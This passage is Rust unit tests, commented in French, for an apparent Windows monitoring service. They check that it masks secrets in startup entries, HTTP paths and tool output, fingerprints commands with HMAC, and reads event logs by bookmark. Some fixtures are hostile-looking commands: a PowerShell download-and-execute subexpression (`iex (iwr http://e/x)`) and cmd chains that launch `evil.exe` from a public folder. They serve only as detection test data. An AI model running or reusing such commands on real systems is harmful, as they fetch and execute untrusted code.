            let t = std::time::Instant::now();
            std::hint::black_box(crate::commun::masquer_secrets(std::hint::black_box(&l)));
            t.elapsed()
        }).min().unwrap_or_default();
        eprintln!("masquer_secrets, {nom} ({} caractères) : {meilleur:?}", l.chars().count());
        if meilleur >= std::time::Duration::from_millis(50) {
            lents.push(format!("{nom} : {meilleur:?}"));
        }
    }
    assert!(lents.is_empty(), "{lents:?}");
}

/// Revue de #324, A324-6 : demarrage.json (lisible par les comptes lecteurs) gardait les commandes de démarrage
/// automatique non masquées. Toute entrée (clé Run, service, WMI, dossier Démarrage, tâche) garde sa commande secrets
/// masqués ; la détection (cible, remarques) lit la commande non masquée, jamais écrite
#[test]
fn demarrage_commandes_masquees() {
    let j = JETON_ESSAI;
    let mut l = Vec::new();
    crate::persistance::ajouter(&mut l, "essai:outil", "Run (HKLM)", "Outil", &format!(r#""C:\O\outil.exe" --password {j} -x"#));
    crate::persistance::ajouter(&mut l, "essai:wmi", "WMI", "Consommateur", &format!("cmd /c net use \\\\srv\\c {j} /user:a"));
    crate::persistance::entrees_de_tache(&mut l, r"\Tache", true, &[crate::persistance::ActionTache::Exec(r"C:\O\outil.exe".into(),
        format!("--token {j}"))]);
    assert!(l.len() == 3, "{} entrées", l.len());
    for (i, e) in l.iter().enumerate() {
        assert!(!fuite_du_jeton(&e.commande), "commande publiée, cas {i}");
        assert!(e.commande_pour_analyse().contains(j), "la détection lit la commande non masquée, cas {i}");
        let json = serde_json::to_string(e).expect("JSON");
        assert!(!fuite_du_jeton(&json) && !json.contains("CommandeAnalysee"), "JSON, cas {i}");
        assert!(!fuite_du_jeton(&crate::persistance::alerter(e, "NOUVEAU démarrage automatique").raisons), "alerte, cas {i}");
    }
    assert!(crate::persistance::cible(l[0].commande_pour_analyse()) == r"C:\O\outil.exe", "cible");
    // Commande sans secret : aucune copie pour l'analyse
    crate::persistance::ajouter(&mut l, "essai:autre", "Run (HKLM)", "Autre", r"C:\O\autre.exe -x");
    assert!(l[3].commande == r"C:\O\autre.exe -x" && l[3].commande_analysee.is_none());
    // Comparaison à la référence. Lue sur le disque (masquée, sans copie d'analyse) : même commande, aucune alerte
    // MODIFIÉE ; ancienne référence non masquée et sans empreinte (écrite avant cette version) : pas d'alerte non plus
    let ref_disque = |commande: &str, empreinte: bool| {
        let mut r = l[0].clone();
        r.commande = commande.into();
        r.commande_analysee = None;
        if !empreinte {
            r.empreinte.clear();
        }
        std::collections::HashMap::from([(r.cle.clone(), r)])
    };
    for (i, reference) in [ref_disque(&l[0].commande, true), ref_disque(l[0].commande_pour_analyse(), false)].iter().enumerate() {
        let mut releve = vec![l[0].clone()];
        let (alertes, modifie) = crate::persistance::comparer(reference, &mut releve, false, &mut Default::default());
        assert!(alertes.is_empty(), "référence du disque, cas {i}");
        // L'ancienne référence non masquée est réécrite (masquée) dès le premier relevé ; la référence masquée ne l'est pas
        assert!(modifie == (i == 1), "réécriture de demarrage.json, cas {i}");
    }
    // Référence en mémoire (copie d'analyse gardée) : un changement du seul secret se voit, sans le montrer
    let mut change = Vec::new();
    crate::persistance::ajouter(&mut change, "essai:outil", "Run (HKLM)", "Outil", &format!(r#""C:\O\outil.exe" --password {j}2 -x"#));
    let reference = std::collections::HashMap::from([(l[0].cle.clone(), l[0].clone())]);
    let (alertes, modifie) = crate::persistance::comparer(&reference, &mut change, false, &mut Default::default());
    assert!(modifie && alertes.len() == 1 && alertes[0].raisons.contains("MODIFIÉ"), "{} alertes", alertes.len());
    assert!(!fuite_du_jeton(&alertes[0].raisons), "alerte MODIFIÉE");
    // Commande d'une tâche bornée : secrets masqués aussi sous la borne
    assert!(crate::persistance::commande_bornee("outil -Password Zq7", "") == ("outil -Password ***".to_string(), Some("outil -Password Zq7".to_string())), "courte");
    assert!(crate::persistance::commande_bornee("outil -x", "") == ("outil -x".to_string(), None), "sans secret");
}

/// Revue de #324, A324-5 et A324-2 : dpi.json (lisible par les comptes lecteurs) gardait la chaîne de requête des
/// requêtes HTTP (jetons, clés d'API) et le chemin coupé à 200 caractères sans masquage : chemin seul, masqué puis coupé
#[test]
fn dpi_chemin_sans_requete_masque_puis_coupe() {
    use crate::dpi::chemin_publie;
    let j = JETON_ESSAI;
    assert!(chemin_publie(&format!("/api/v1/f?token={j}&x=1")) == "/api/v1/f", "cas 0");
    assert!(chemin_publie(&format!("/f#frag{j}")) == "/f", "cas 1");
    assert!(chemin_publie("/index.html") == "/index.html", "cas 2");
    assert!(chemin_publie("").is_empty(), "cas 3");
    // Revue de #328, S328-04 : masquer d'abord, couper ensuite ; un « ? » brut dans le mot de passe d'une adresse
    // absolue ne laisse plus son début
    let m = chemin_publie(&format!("http://compte:debut?{j}@h/"));
    assert!(!fuite_du_jeton(&m) && !m.contains("debut") && m.starts_with("http://compte:"), "S328-04, {} caractères", m.len());
    let m = chemin_publie(&format!("http://admin:{j}@exemple.test/f?x=1"));
    assert!(!fuite_du_jeton(&m) && m.ends_with("@exemple.test/f"), "forme absolue (mandataire), {} caractères", m.len());
    assert!(!fuite_du_jeton(&chemin_publie(&format!("/api/token={j}/x"))));
    // Secret à cheval sur la coupe à 200 : masqué avant la coupe, à toute position
    for coupe in 180..=200 + SECRET_COUPE.len() {
        let cible = format!("/{}/http://admin:{SECRET_COUPE}@exemple.test/f", "x".repeat(coupe - 30));
        let p = chemin_publie(&cible);
        assert!(!fuite_du_secret(&p) && p.chars().count() <= 200, "coupe {coupe}");
    }
    // Contrôle du source : la session HTTP publiée passe par `chemin_publie`
    let dpi = include_str!("dpi.rs");
    assert!(dpi.contains("let chemin = chemin_publie(premiere.split_whitespace().nth(1).unwrap_or(\"\"));"));
    assert!(!dpi.contains(".nth(1).unwrap_or(\"\").chars().take(200)"));
}

/// Revue de #324, A324-3 : la sortie d'erreur des outils lancés par le service (curl des notifications et de la mise à
/// jour, schtasks de la relance, PowerShell du blocage, gpupdate, téléchargement des listes) était coupée sans masquage,
/// puis journalisée : masquée sur le texte entier, puis coupée
#[test]
fn sortie_d_outil_masquee_puis_coupee() {
    use crate::commun::sortie_publiee;
    let j = JETON_ESSAI;
    let m = sortie_publiee(format!("  curl: (22) https://admin:{j}@exemple.test/ : 401 --password {j}\r\n").as_bytes(), 300);
    assert!(!fuite_du_jeton(&m) && m.starts_with("curl: (22)") && !m.ends_with('\n'), "{} caractères", m.len());
    for coupe in 280..=300 + SECRET_COUPE.len() {
        let sortie = format!("{} https://admin:{SECRET_COUPE}@exemple.test/f", "x".repeat(coupe - 20));
        let m = sortie_publiee(sortie.as_bytes(), 300);
        assert!(!fuite_du_secret(&m) && m.chars().count() <= 300, "coupe {coupe}");
    }
    assert!(sortie_publiee(b"\xff erreur", 300) == "\u{fffd} erreur", "octets non UTF-8");
    // Contrôle du source : plus aucune sortie d'outil coupée ou rendue sans masquage
    for (nom, src) in [("notifications.rs", include_str!("notifications.rs")), ("relance.rs", include_str!("relance.rs")),
                       ("maj.rs", include_str!("maj.rs")), ("blocage.rs", include_str!("blocage.rs")), ("gpo.rs", include_str!("gpo.rs")),
                       ("menaces.rs", include_str!("menaces.rs"))] {
        for motif in [".stderr).trim().chars().take(", ".stderr).chars().take(", ".stderr).trim().to_string()", ".stdout).trim().to_string()) }"] {
            assert!(!src.contains(motif), "{nom} : {motif}");
        }
    }
}

/// Revue de #328, D1 : une apostrophe dans un mot d'option (`O'Brien`, `-m'it`, `d'Arc`) n'ouvre plus un guillemet
/// jusqu'à la fin de la ligne, qui avalait les secrets suivants ; un guillemet jamais fermé au milieu d'un mot
/// (`--name="abc …`) est relu comme une ligne (D3) ; le guillemet collé à `-p` de mysql reste lu comme un mot
#[test]
fn masquer_secrets_apostrophe_dans_un_mot() {
    use crate::commun::masquer_secrets;
    for (i, (ligne, attendu)) in [
        ("tool --author=O'Brien -Password Secret123", "tool --author=O'Brien -Password ***"),
        ("tool -m'it -Password Secret123", "tool -m'it -Password ***"),
        ("tool --name=d'Arc --token Secret123", "tool --name=d'Arc --token ***"),
        // Apostrophe refermée plus loin : sans la règle de D1, tout ce qui la sépare devenait un seul mot
        ("tool --author=O'Brien -Password Secret123 'x'", "tool --author=O'Brien -Password *** 'x'"),
        ("tool --name=\"abc -Password Secret123", "tool --name=\"abc -Password ***"),
        ("tool -x'abc -Password Secret123", "tool -x'abc -Password ***"),
        ("mysql -u root -p'Secret123 Secret123'", "mysql -u root -p***"),
        ("tool -p'abc -Password Secret123", "tool -p'abc -Password ***"),
    ].into_iter().enumerate() {
        let m = masquer_secrets(ligne);
        assert!(m == attendu, "cas {i}");
        assert!(masquer_secrets(&m) == m, "masquage stable, cas {i}");
    }
}

/// RFC 4231, cas 1, 2 et 6 : HMAC-SHA256 écrit sur le SHA-256 déjà utilisé (aucune dépendance ajoutée)
#[test]
fn hmac_sha256_rfc4231() {
    use crate::commun::hmac_sha256;
    let hex = |o: [u8; 32]| o.iter().map(|b| format!("{b:02x}")).collect::<String>();
    assert!(hex(hmac_sha256(&[0x0b; 20], b"Hi There")) == "b0344c61d8db38535ca8afceaf0bf12b881dc200c9833da726e9376c2e32cff7", "cas 1");
    assert!(hex(hmac_sha256(b"Jefe", b"what do ya want for nothing?")) == "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843", "cas 2");
    assert!(hex(hmac_sha256(&[0xaa; 131], b"Test Using Larger Than Block-Size Key - Hash Key First"))
        == "60e431591ee0b67f0d8a26aacbf5b77f8e0bc6213728c5140546040f0ee37f54", "cas 6");
    assert!(crate::persistance::cle_depuis_hex(&"ab".repeat(32)).is_some() && crate::persistance::cle_depuis_hex(&"00".repeat(32)).is_none()
        && crate::persistance::cle_depuis_hex("ab").is_none() && crate::persistance::cle_depuis_hex(&"zz".repeat(32)).is_none(), "clé relue");
}

/// Revue de #328, S328-01 : la cible d'un démarrage automatique (champ `Cible`, `chemin` et `processus` des alertes PER)
/// était extraite de la commande non masquée et publiée telle quelle ; elle est publiée masquée, la cible non masquée
/// reste en mémoire pour la signature et les remarques. Une commande qui ne commence pas par un chemin de lecteur ne
/// fait plus avaler ses blancs à la cible
#[test]
fn demarrage_cible_masquee() {
    let j = JETON_ESSAI;
    for (i, commande) in [format!(r"cmd /c set A_TOKEN={j}& C:\x\app.exe"), format!("PGPASSWORD={j} psql.exe -h db"),
                          format!(r"net use Z: \\srv\s {j} /user:moi & C:\x\app.exe"), format!("https://{j}@exemple.test/x.exe")]
        .iter().enumerate() {
        let mut l = Vec::new();
        crate::persistance::ajouter(&mut l, "essai:outil", "Run (HKLM)", "Outil", commande);
        let mut e = l.into_iter().next().expect("entrée");
        crate::persistance::evaluer_entree(&mut e, &mut |_| String::new());
        assert!(!fuite_du_jeton(&e.cible), "cible, cas {i}");
        let a = crate::persistance::alerter(&e, "NOUVEAU démarrage automatique");
        assert!(!fuite_du_jeton(&a.chemin) && !fuite_du_jeton(&a.processus), "alerte, cas {i}");
        assert!(!fuite_du_jeton(&serde_json::to_string(&e).expect("JSON")), "JSON, cas {i}");
    }
    // Cible d'une commande qui commence par un programme sans chemin : le premier mot, pas une suite de mots
    assert!(crate::persistance::cible(&format!(r"cmd /c set A_TOKEN={j}& C:\x\app.exe")).to_lowercase().ends_with("cmd.exe"), "premier mot");
    assert!(crate::persistance::cible(r"C:\Program Files\O\outil.exe -x") == r"C:\Program Files\O\outil.exe", "chemin à blancs");
    // Contrôle du source : le relevé passe par `evaluer_entree`
    assert!(include_str!("persistance.rs").contains("evaluer_entree(e, signataire);"));
}

/// Revue de #328, D2 et S328-02 : demarrage.json garde une empreinte à clé (HMAC-SHA256, clé locale réservée à SYSTEM)
/// de la commande non masquée ; après un redémarrage (référence relue du disque, sans copie d'analyse), un changement
/// à l'intérieur d'une zone masquée (secret, sous-expression PowerShell) lève PER-002, sans montrer le secret. Une
/// référence sans empreinte (écrite avant cette version, ou clé neuve) l'enregistre sans alerte. Une zone masquée qui
/// contient un métacaractère de cmd donne une remarque
#[test]
fn demarrage_empreinte_a_cle() {
    let releve = |commande: &str| {
        let mut l = Vec::new();
        crate::persistance::ajouter(&mut l, "essai:outil", "Run (HKCU)", "Outil", commande);
        l.into_iter().next().expect("entrée")
    };
    let disque = |e: &crate::commun::EntreeDemarrage| -> crate::commun::EntreeDemarrage {
        serde_json::from_str(&serde_json::to_string(e).expect("JSON")).expect("relu")
    };
    let avant = releve(r#"outil.exe -Token "$(iex (iwr http://e/x))""#);
    let apres = releve(r#"outil.exe -Token "$(iex (iwr http://e/y))""#);
    assert!(avant.commande == apres.commande, "textes publiés identiques");
    assert!(avant.empreinte.len() == 67 && avant.empreinte.starts_with("v2-") && avant.empreinte != apres.empreinte, "empreintes");
    let json = serde_json::to_string(&avant).expect("JSON");
    assert!(json.contains("\"Empreinte\"") && !json.contains("iex"), "JSON de {} octets", json.len());
    let reference = std::collections::HashMap::from([(avant.cle.clone(), disque(&avant))]);
    let (alertes, _) = crate::persistance::comparer(&reference, &mut [apres.clone()], false, &mut Default::default());
    assert!(alertes.len() == 1 && alertes[0].raisons.contains("MODIFIÉ"), "{} alertes après un redémarrage", alertes.len());
    // Même commande : rien
    let (alertes, modifie) = crate::persistance::comparer(&reference, &mut [avant.clone()], false, &mut Default::default());
    assert!(alertes.is_empty() && !modifie, "même commande");
    // Référence sans empreinte : enregistrée sans alerte
    let mut ancienne = disque(&avant);
    ancienne.empreinte.clear();
    let reference = std::collections::HashMap::from([(avant.cle.clone(), ancienne)]);
    let (alertes, modifie) = crate::persistance::comparer(&reference, &mut [apres.clone()], false, &mut Default::default());
    assert!(alertes.is_empty() && modifie, "référence sans empreinte : {} alertes", alertes.len());
    // S328-02 : métacaractère de cmd dans une zone masquée
    let mut e = releve(r"cmd /c set A_TOKEN='abc & C:\Users\Public\evil.exe & ' & C:\legit.exe");
    crate::persistance::evaluer_entree(&mut e, &mut |_| String::new());
    assert!(e.remarque.contains(crate::persistance::REMARQUE_ZONE_MASQUEE), "remarque");
    let mut e = releve("outil.exe --password abc123 -x & echo fin");
    crate::persistance::evaluer_entree(&mut e, &mut |_| "Éditeur".into());
    assert!(!e.remarque.contains(crate::persistance::REMARQUE_ZONE_MASQUEE), "aucune remarque sans métacaractère masqué");
}

/// Revue de #328, D5 : une tâche tronquée se compare par son empreinte seule ; une ancienne référence tronquée (marque
/// « sha256 », sans empreinte) n'alerte pas après la mise à jour, même si le texte publié a changé de longueur
#[test]
fn demarrage_tache_tronquee_par_empreinte() {
    let args = format!("--token abc123 {}", "x".repeat(5000));
    let mut l = Vec::new();
    crate::persistance::entrees_de_tache(&mut l, r"\Tache", true, &[crate::persistance::ActionTache::Exec(r"C:\O\outil.exe".into(), args)]);
    let e = l.into_iter().next().expect("entrée");
    assert!(e.commande.contains("[tronquée, hmac-sha256 "), "marque");
    let mut ancienne = e.clone();
    ancienne.commande = format!(r"C:\O\outil.exe --token abc123 {} [tronquée, sha256 {}]", "x".repeat(4000), "0".repeat(64));
    ancienne.commande_analysee = None;
    ancienne.empreinte.clear();
    let reference = std::collections::HashMap::from([(e.cle.clone(), ancienne.clone())]);
    let (alertes, modifie) = crate::persistance::comparer(&reference, &mut [e.clone()], false, &mut Default::default());
    assert!(alertes.is_empty() && modifie, "ancienne référence tronquée : {} alertes", alertes.len());
    ancienne.empreinte = format!("v2-{}", "f".repeat(64));
    let reference = std::collections::HashMap::from([(e.cle.clone(), ancienne)]);
    let (alertes, _) = crate::persistance::comparer(&reference, &mut [e.clone()], false, &mut Default::default());
    assert!(alertes.len() == 1, "empreinte différente : {} alertes", alertes.len());
}

/// Revue de #328, S328-03 : une référence relue de demarrage.json (écrite non masquée avant cette version) est masquée à
/// la lecture : même recopiée par un relevé des tâches incomplet, elle n'est jamais réécrite non masquée. Clé neuve :
/// les empreintes relues ne valent plus rien, elles sont oubliées (enregistrées sans alerte au premier relevé)
#[test]
fn demarrage_reference_masquee_a_la_lecture() {
    let j = JETON_ESSAI;
    let ancienne = crate::commun::EntreeDemarrage { cle: r"Tâche planifiée|\T".into(), categorie: "Tâche planifiée".into(), nom: r"\T".into(),
        commande: format!("o.exe --token {j}"), cible: format!("o.exe --token {j}"), empreinte: "a".repeat(64), ..Default::default() };
    let reference = crate::persistance::reference_relue(vec![ancienne.clone()], false);
    let r = reference.get(&ancienne.cle).expect("entrée");
    assert!(!fuite_du_jeton(&r.commande) && !fuite_du_jeton(&r.cible) && r.empreinte == ancienne.empreinte, "masquée à la lecture");
    let mut releve = vec![crate::commun::EntreeDemarrage { anomalie: true, nom: crate::persistance::anomalie_incomplet("test").0,
        cle: "x".into(), categorie: "Tâche planifiée".into(), commande: "x".into(), ..Default::default() }];
    assert!(crate::persistance::garder_taches_non_vues(&reference, &mut releve), "relevé incomplet");
    assert!(releve.iter().all(|e| !fuite_du_jeton(&serde_json::to_string(e).expect("JSON"))), "recopie masquée");
    let neuve = crate::persistance::reference_relue(vec![ancienne], true);
    assert!(neuve.values().all(|e| e.empreinte.is_empty()), "clé neuve : empreintes oubliées");
    assert!(include_str!("persistance.rs").contains("let reference = reference_relue(sauvegarde.unwrap_or_default(), cle_empreintes().neuve);"));
}

/// Revue de #328, S328-07 : l'empreinte publiée ne sert plus d'oracle en ligne. Elle porte sur l'emplacement exact de
/// l'entrée (ruche et SID, chemin de clé et nom de valeur, chemin de tâche et action, fichier, consommateur WMI) suivi de
/// la commande : la même commande posée ailleurs (valeur Run d'un compte standard) donne une autre empreinte. Même
/// emplacement et même commande : même empreinte, d'un démarrage à l'autre (clé relue). Ancienne empreinte, sans
/// emplacement : réenregistrée sans alerte
#[test]
fn demarrage_empreinte_par_emplacement() {
    use crate::persistance::{empreinte_commande, source_tache};
    let commande = r"C:\o\outil.exe --password Ete2026";
    let tache = source_tache(r"\Sauvegarde", 0);
    let run = r"registre:HKU\S-1-5-21-1-2-3-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Run|Sauvegarde";
    assert!(empreinte_commande(&tache, commande) != empreinte_commande(run, commande), "deux emplacements, deux empreintes");
    assert!(empreinte_commande(&tache, commande) == empreinte_commande(&tache, commande), "même emplacement, même empreinte");
    assert!(empreinte_commande(&tache, commande) != empreinte_commande(&source_tache(r"\Sauvegarde", 1), commande), "action suivante");
    // Séparateur 0x00 : l'emplacement ne peut pas déborder sur la commande
    assert!(empreinte_commande("a", "bc") != empreinte_commande("ab", "c"), "séparation de l'emplacement et de la commande");
    // La marque d'une tâche tronquée porte la même empreinte que l'entrée
    let mut l = Vec::new();
    let args = format!("--password Ete2026 {}", "x".repeat(5000));
    crate::persistance::entrees_de_tache(&mut l, r"\Sauvegarde", true, &[crate::persistance::ActionTache::Exec(r"C:\o\outil.exe".into(), args.clone())]);
    let e = l.into_iter().next().expect("entrée");
    assert!(e.empreinte == empreinte_commande(&tache, &format!(r"C:\o\outil.exe {args}")) && e.commande.ends_with(&format!("hmac-sha256 {}]", e.empreinte)),
        "marque de la tâche tronquée");
    // Empreinte d'avant (64 caractères hexadécimaux, sans emplacement) : réenregistrée sans alerte
    let mut ancienne = e.clone();
    ancienne.empreinte = "c".repeat(64);
    ancienne.commande_analysee = None;
    let reference = std::collections::HashMap::from([(e.cle.clone(), ancienne)]);
    let (alertes, modifie) = crate::persistance::comparer(&reference, &mut [e.clone()], false, &mut Default::default());
    assert!(alertes.is_empty() && modifie, "ancienne empreinte : {} alertes", alertes.len());
    // Contrôle du source : chaque relevé passe son emplacement (ruche du registre, chemin de tâche, fichier, WMI)
    let src = include_str!("persistance.rs").replace("\r\n", "\n");
    for motif in ["valeurs(l, &hklm, \"HKLM\", RUN, KEY_WOW64_64KEY,", "valeurs(l, &hku, \"HKU\", &format!(r\"{sid}\\{RUN}\"),",
                  "&format!(\"fichier:{chemin}\")", "&format!(r\"wmi:root\\subscription:{classe}.Name={nom}\")",
                  "let source = source_tache(chemin, i);"] {
        assert!(src.contains(motif), "emplacement : {motif}");
    }
}

/// Revue de #328, S328-08 : la remarque des zones masquées voit aussi la syntaxe d'exécution de PowerShell et de cmd
/// (`$(`, `;`, accent grave, parenthèses, `%`, `!`, retour à la ligne), pas seulement `& | < > ^`
#[test]
fn demarrage_zone_masquee_syntaxe_powershell() {
    let evaluee = |commande: &str| {
        let mut l = Vec::new();
        crate::persistance::ajouter(&mut l, "essai:outil", "Run (HKCU)", "Outil", commande);
        let mut e = l.into_iter().next().expect("entrée");
        crate::persistance::evaluer_entree(&mut e, &mut |_| "Éditeur".into());
        e.remarque.contains(crate::persistance::REMARQUE_ZONE_MASQUEE)
    };
    for (i, commande) in [r#"powershell -c Connect-X -Token "$(Start-Process C:\Users\Public\e.exe)""#,
                          r#"outil.exe --password "a;b""#, "outil.exe --password \"a`b\"", r#"outil.exe --password "%TEMP%x""#,
                          r#"outil.exe --password "a!b!""#, r#"outil.exe --password "a&b""#].iter().enumerate() {
        assert!(evaluee(commande), "syntaxe d'exécution masquée, cas {i}");
    }
    for (i, commande) in ["outil.exe --password Abc-123_x.y:z/+=~@#", "outil.exe --token abc123 & echo (fin)"].iter().enumerate() {
        assert!(!evaluee(commande), "jeton simple, cas {i}");
    }
}

/// Revue de #328, E1 : une clé des empreintes neuve (créée, remplacée) ou gardée en mémoire seulement se voit dans la
/// santé de la collecte Persistance (détail publié ; état partiel tant que la clé n'est pas sur le disque), pas seulement
/// dans le journal
#[test]
fn demarrage_cle_dans_la_sante() {
    use crate::persistance::{sante_cle, EtatCle};
    assert!(sante_cle(EtatCle::Relue) == (false, ""), "clé relue : rien");
    let (degradee, detail) = sante_cle(EtatCle::Creee);
    assert!(!degradee && detail.contains("clé des empreintes neuve"), "créée");
    let (degradee, detail) = sante_cle(EtatCle::Remplacee);
    assert!(!degradee && detail.contains("clé des empreintes neuve"), "remplacée");
    let (degradee, detail) = sante_cle(EtatCle::EnMemoire);
    assert!(degradee && detail.contains("mémoire"), "en mémoire");
    let (degradee, detail) = sante_cle(EtatCle::Absente);
    assert!(degradee && !detail.is_empty(), "absente");
    let n = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(n.contains("let (cle_degradee, detail_cle) = persistance::sante_cle(persistance::cle_empreintes().etat);"));
    assert!(n.contains("} else if cle_degradee {\n                        collectes::partielle(Collecte::Persistance, detail_cle);"));
    assert!(n.contains("collectes::detail(Collecte::Persistance, detail_cle);"));
}

/// Revue de #328, E3 : un premier mot qui commence par « % » (variable non résolue) est lu comme un chemin à blancs,
/// jusqu'à la première extension connue
#[test]
fn cible_variable_non_resolue_chemin_a_blancs() {
    assert!(crate::persistance::cible(r"%UNSET_VAR%\App Dir\x.exe -a") == r"%UNSET_VAR%\App Dir\x.exe", "variable non résolue");
}

/// Lecture d'une fenêtre par signet (vu sur le poste en v4.4 : journal Sécurité de 1 Go, chaque requête par plage de
/// numéros le parcourait en entier et dépassait le délai d'EvtNext) : seuls les numéros de (dernier, fin] sont traités,
/// on s'arrête au premier au-delà
#[test]
fn fenetre_par_signet_place() {
    use crate::evenements::{place_dans_fenetre, Place};
    assert_eq!(place_dans_fenetre(Some(11), 10, 20), Place::Traiter);
    assert_eq!(place_dans_fenetre(Some(20), 10, 20), Place::Traiter);
    assert_eq!(place_dans_fenetre(Some(10), 10, 20), Place::Ignorer);
    assert_eq!(place_dans_fenetre(Some(3), 10, 20), Place::Ignorer);
    assert_eq!(place_dans_fenetre(Some(21), 10, 20), Place::Arreter);
    // Numéro illisible : traité, comme avec la requête par plage (rien n'est perdu)
    assert_eq!(place_dans_fenetre(None, 10, 20), Place::Traiter);
    // Numéro lu dans le bloc System seulement, jamais dans les données (S332-02)
    let x = "<Event><System><EventID>4663</EventID><EventRecordID>15</EventRecordID></System><EventData><Data Name='a'><EventRecordID>99</EventRecordID></Data></EventData></Event>";
    assert_eq!(crate::evenements::numero_evenement(x), Some(15));
    let y = "<Event><System><EventID>4663</EventID></System><EventData><Data Name='a'><EventRecordID>99</EventRecordID></Data></EventData></Event>";
    assert_eq!(crate::evenements::numero_evenement(y), None);
}

/// Témoins de la lecture par signet (D-19), choisis parmi les événements présents (numéro, identifiant, dans l'ordre du
/// journal) : (numéro écarté par le filtre où poser le signet, identifiant retenu par le filtre, numéro du premier
/// événement retenu après le signet), les plus récents d'abord, `max` au plus. Rien : le cas ne peut pas être essayé
fn temoins_signet(evenements: &[(u64, u32)], max: usize) -> Vec<(u64, u32, u64)> {
    let mut v = Vec::new();
    // Le premier événement suivant d'un autre identifiant : donc le premier du filtre « cet identifiant » après le signet
    let mut suivant: Option<(u64, u32)> = None;
    for paire in evenements.windows(2).rev() {
        if v.len() == max {
            break;
        }
        let [(numero, id), apres] = paire else { continue };
        if apres.1 != *id {
            suivant = Some(*apres);
        }
        if let Some((numero_retenu, id_retenu)) = suivant {
            v.push((*numero, id_retenu, numero_retenu));
        }
    }
    v
}

/// D-19 : le choix des témoins : un signet sur un événement écarté et un événement retenu après, jamais l'un sans l'autre ;
/// rien à essayer se voit (liste vide, qui fait échouer `fenetre_par_signet_egale_plage`)
#[test]
fn fenetre_par_signet_temoins() {
    assert!(temoins_signet(&[], 20).is_empty(), "journal vide");
    assert!(temoins_signet(&[(1, 10)], 20).is_empty(), "un seul événement");
    assert!(temoins_signet(&[(1, 10), (2, 10), (3, 10)], 20).is_empty(), "un seul identifiant : rien d'écarté");
    assert_eq!(temoins_signet(&[(1, 10), (2, 11)], 20), [(1, 11, 2)]);
    // Numéros à trous ; après le dernier changement d'identifiant, plus de témoin retenu
    let e = [(1, 10), (4, 10), (5, 11), (8, 12), (9, 12)];
    assert_eq!(temoins_signet(&e, 20), [(5, 12, 8), (4, 11, 5), (1, 11, 5)]);
    assert_eq!(temoins_signet(&e, 1), [(5, 12, 8)], "les plus récents d'abord");
    for (signet, id, retenu) in temoins_signet(&e, 20) {
        assert!(e.iter().any(|&(n, i)| n == signet && i != id), "signet sur un événement écarté");
        assert_eq!(e.iter().find(|&&(n, i)| n > signet && i == id).map(|x| x.0), Some(retenu), "premier événement retenu après le signet");
    }
}

/// Sur un vrai journal (Application, lu sans élévation, rien n'y est écrit) : la lecture par signet rend exactement les
/// événements de la requête par plage, dans le même ordre, pour plusieurs fenêtres ; et une fenêtre vide quand
/// dernier == fin. Cas de production (4688, 4663) : signet sur un événement que le filtre écarte. Un journal qui ne donne
/// rien à comparer, ou pas de témoins, fait échouer le test (D-19) : il n'a rien prouvé
#[test]
fn fenetre_par_signet_egale_plage() {
    use crate::evenements::{historique, lire_apres_signet, lire_fenetre, numero_extreme, Lecture};
    let canal = "Application";
    let n = numero_extreme(canal, true).expect("journal Application illisible : la lecture par signet n'a pas été essayée");
    let premier = numero_extreme(canal, false).expect("journal Application illisible : la lecture par signet n'a pas été essayée");
    let motif_numero = regex::Regex::new(r"<EventRecordID>(\d+)</EventRecordID>").unwrap();
    let motif_id = regex::Regex::new(r"<EventID[^>]*>(\d+)</EventID>").unwrap();
    let numeros = |xml: &str| motif_numero.captures(xml).map(|m| m[1].parse::<u64>().unwrap());
    let mut compares = 0;
    for (dernier, fin) in [(n.saturating_sub(40), n), (n.saturating_sub(25), n.saturating_sub(5)), (premier.saturating_sub(1), premier + 30), (n, n),
                           (n.saturating_sub(10_000).max(1), n)] {
        for conditions in ["(Level=4 or Level=0)", "(EventID=999999)", "(Level=2 or Level=3 or Level=4 or Level=0)"] {
            let mut attendus = Vec::new();
            let q = format!("*[System[(EventRecordID > {dernier}) and (EventRecordID <= {fin}) and ({conditions})]]");
            assert_eq!(historique(canal, &q, &mut |x| attendus.extend(numeros(&x))), Lecture::Complete);
            let mut lus = Vec::new();
            assert_eq!(lire_fenetre(canal, conditions, dernier, fin, &mut |x| lus.extend(numeros(&x))), Lecture::Complete);
            assert_eq!(lus, attendus, "fenêtre ({dernier}, {fin}], {conditions}");
            // Le chemin par signet lui-même, sans le repli (prérelecture de #332) : il doit aboutir et rendre la même chose
            if dernier > 0 {
                let mut direct = Vec::new();
                assert_eq!(lire_apres_signet(canal, conditions, dernier, fin, &mut |x| direct.extend(numeros(&x))), Some(Lecture::Complete));
                assert_eq!(direct, attendus, "signet ({dernier}, {fin}], {conditions}");
                compares += attendus.len();
            }
        }
    }
    assert!(compares > 0, "aucun événement comparé par le chemin du signet (journal Application vide ?) : rien n'a été vérifié");
    // Cas courant en production (4688, 4663) : signet sur un événement que le filtre écarte, événements retenus après
    let mut presents: Vec<(u64, u32)> = Vec::new();
    assert_eq!(historique(canal, &format!("*[System[(EventRecordID > {}) and (EventRecordID <= {n})]]", n.saturating_sub(5000)), &mut |x| {
        let id = motif_id.captures(&x).and_then(|m| m[1].parse().ok());
        presents.extend(numeros(&x).zip(id));
    }), Lecture::Complete);
    let temoins = temoins_signet(&presents, 2);
    assert!(!temoins.is_empty(), "aucun témoin parmi {} événement(s) du journal Application (il en faut deux d'identifiants différents) : \
             le signet sur un événement écarté par le filtre n'a pas été vérifié", presents.len());
    for (d, id, retenu) in temoins {
        // Les événements attendus viennent de `presents`, lus sans signet : une seule requête par témoin, celle du signet
        let conditions = format!("(EventID={id})");
        assert!(presents.iter().any(|&(x, i)| x == d && i != id), "témoin écarté : {conditions} sur {d}");
        let attendus: Vec<u64> = presents.iter().filter(|&&(x, i)| x > d && i == id).map(|&(x, _)| x).collect();
        assert_eq!(attendus.first(), Some(&retenu), "témoin retenu, {conditions} après {d}");
        let mut direct = Vec::new();
        assert_eq!(lire_apres_signet(canal, &conditions, d, n, &mut |x| direct.extend(numeros(&x))), Some(Lecture::Complete));
        assert_eq!(direct, attendus, "signet hors filtre sur {d}, {conditions}");
    }
}
